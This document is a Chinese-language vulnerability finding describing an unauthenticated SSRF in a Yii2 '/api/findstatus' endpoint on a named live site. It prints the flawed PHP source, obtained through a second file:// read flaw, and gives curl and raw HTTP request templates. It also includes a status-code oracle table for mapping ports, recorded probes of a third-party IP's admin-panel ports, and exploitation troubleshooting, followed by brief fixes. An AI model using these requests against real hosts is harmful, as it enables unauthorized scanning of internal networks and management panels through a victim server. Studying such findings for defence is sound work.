# Yii2 /api/findstatus：零鉴权、免签名的 SSRF + 状态码 oracle

来源：task#244 / finding_id=3457（verified / confirmed / high）
实例：`https://9-bill.com/api/findstatus`（Yii2，PHP5.6/Apache，YII_DEBUG=true）

## 1. 根因（源码，非推断）

同站 `/api/getwebcode` 的 `file://` 任意读可读出 `controllers/ApiController.php`：

```php
public function beforeAction($action){ return true; }   // 第 21-23 行：显式跳过 CSRF/鉴权

function actionFindstatus()                             // 第 209-243 行
{
    if(\yii::$app->request->isPost){
        $input = \yii::$app->request->post();
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
        curl_setopt($ch, CURLOPT_URL, $input['url']);    // ← 无 key 校验、无 scheme/内网白名单
        curl_setopt($ch, CURLOPT_HTTPHEADER, array(/*...*/));
        curl_setopt($ch, CURLOPT_POST, false);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 30);
        $response = curl_exec($ch);
        $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        if($error=curl_error($ch)){ die($error); }       // ← 连接错误原文直接 die 出来
        curl_close($ch);
        return $code;                                    // ← 上游状态码原样返回
    } else {
        echo json_encode(['status'=>404,'messages'=>'error request status']); exit;
    }
}
```

对比同文件第 43 行的 `actionGetwebcode`：那里至少要求 `key == sha256(web + <硬编码盐>)`；
`actionFindstatus` **连这道门槛都没有**，任何人拿到 URL 即可用该主机做代理探测。
服务端还关掉了 SSL 校验，且未限制 `CURLOPT_PROTOCOLS`（`file://` 等协议亦可尝试）。

## 2. 请求模板

```http
POST /api/findstatus HTTP/1.1
Host: <oracle-host>
Content-Type: application/x-www-form-urlencoded
Content-Length: <len>
Connection: close

url=<URL-ENCODED 探测目标>
```

```bash
curl -sS -k -m 90 --http1.1 --noproxy '*' \
     -d "url=http://127.0.0.1:1/" \
     "https://<oracle-host>/api/findstatus" \
     -w ' [outer=%{http_code} t=%{time_total}s]\n'
```

外层 HTTP 恒为 200，**真值只看 body**：一个纯数字，或一段 curl_error 原文。

## 3. 判据：六档互异

| 探测 URL | body | 含义 |
|---|---|---|
| `http://<活主机>/` | `200` | 上游正常 |
| `http://<活主机>/<不存在路径>` | `404` | 404 未被吞成 200（排除统一拦截层伪造） |
| `http://<活主机>:<门禁端口>/` | `403` | 端口开放且被 WAF/面板门禁拦 |
| `http://<活主机>/`（裸 IP 无 Host） | `400` | 真 nginx 缺 Host 的 400，证明请求确实到达该主机 |
| `http://127.0.0.1:1/` | `Failed connect to 127.0.0.1:1; Connection refused` | 端口关闭（连接层错误单独成档） |
| `http://10.255.255.1/` | `Connection timed out after 30001 milliseconds` | 路由黑洞；耗时 ≈30s 证明真的发了请求 |

`refused` vs `403` vs `404` 三档互异 = 可当**端口存活 + 服务门禁**扫描器用，
这正是它比普通盲 SSRF 有价值的地方。

## 4. 判活/判真三步（缺一不可）

1. **200 基线**：活主机根路径 → `200`。
2. **404 差分**：活主机不存在路径 → `404`。若也回 `200` ⇒ 存在统一拦截层伪造，本条**不成立**。
3. **超时档**：不可路由地址 → 30s 后的 `Connection timed out`。若即时返回数字 ⇒ 未真实发请求，本条**不成立**。

三步全过才可把后续数字当作真实上游状态。

## 5. 实测（打第三方源站管理面）

对目标源站 `177.3.41.249` 点值抽样（串行，间隔 ≥3s）：

```
http://177.3.41.249/            → 400   # 真 nginx 缺 Host
https://177.3.41.249:16832/     → 404   # 面板端口 TCP 可达（非 refused）
https://177.3.41.249:16832/login→ 404
http://177.3.41.249:888/        → 403
http://177.3.41.249:888/pma/    → 403
```

与 `:80 → 400` 形成三档互异 ⇒ 逐目标真实发请求，可用于定位管理面板端口。

## 6. 能力边界（为什么是 high 不是 critical）

- 有：任意 host/port/scheme 的服务端请求（无白名单）、状态码与 curl 错误原文回显、无需任何凭据或签名。
- 无：**不返回响应正文/响应头**，无数据外带；未直接取得主机权限。
- 因此定位为「盲打但有精确回显」的 SSRF oracle，适合做内网/管理面测绘与验证，不适合直接读数据。
- 若同主机另有全回显 `file://` 读（如本例的 getwebcode），两者叠加才升级为 critical。

## 7. 失败/降级原因

| 现象 | 原因与处理 |
|---|---|
| body 恒为 `{"status":404,"messages":"error request status"}` | 用了 GET；必须 POST form |
| 所有 url 都回同一数字 | 统一拦截层/WAF 伪造，或该 action 已被改写 → 本条不成立 |
| 500 + Yii2 调试页 | `YII_DEBUG=true` 正常现象，可顺手从异常页读源码确认 sink |
| 每次都是 curl 本地超时（`Operation timed out after N ms`） | `-m` 小于服务端 30s，调到 70~90 |
| 走平台代理后全阴性/秒回 | mitm 改写或断流；必须 `--noproxy '*'` |
| body 为空 / 数字为 0 | url 漏了 scheme（写 `127.0.0.1` 而非 `http://127.0.0.1`） |
| 需要 HTTP/2 报 PROTOCOL_ERROR | 固定 `--http1.1` |

## 8. 修复

- 删除该 action（服务端不应代为请求任意 URL）。
- 必须保留时：目标域名白名单 + 禁内网段/回环/云元数据地址 + 限制 `CURLOPT_PROTOCOLS` 仅 http/https。
- 只返回布尔存活，不回显上游状态码与 curl 错误原文（后者本身就是拓扑信息）。
- 生产关闭 `YII_DEBUG`。